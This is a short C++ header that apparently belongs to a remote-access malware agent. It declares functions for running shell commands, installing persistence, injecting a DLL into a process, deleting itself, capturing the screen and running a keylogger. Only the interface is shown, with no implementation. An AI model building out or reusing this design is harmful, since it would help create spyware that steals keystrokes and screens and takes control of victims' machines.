#ifndef AGENT_COMMANDS_HPP
#define AGENT_COMMANDS_HPP

#include "../common/socket_common.h"
#include <string>

class AgentCommands {
public:
    static std::string execute_shell(const std::string& cmd);
    static std::string collect_system_info();
    static std::string install_persistence();
    static std::string inject_dll(const std::string& process_name, const std::string& dll_path);
    static std::string self_delete();
    static std::string capture_screen();

    static void start_keylogger();
    static void stop_keylogger();
    static std::string get_keylog();
};

#endif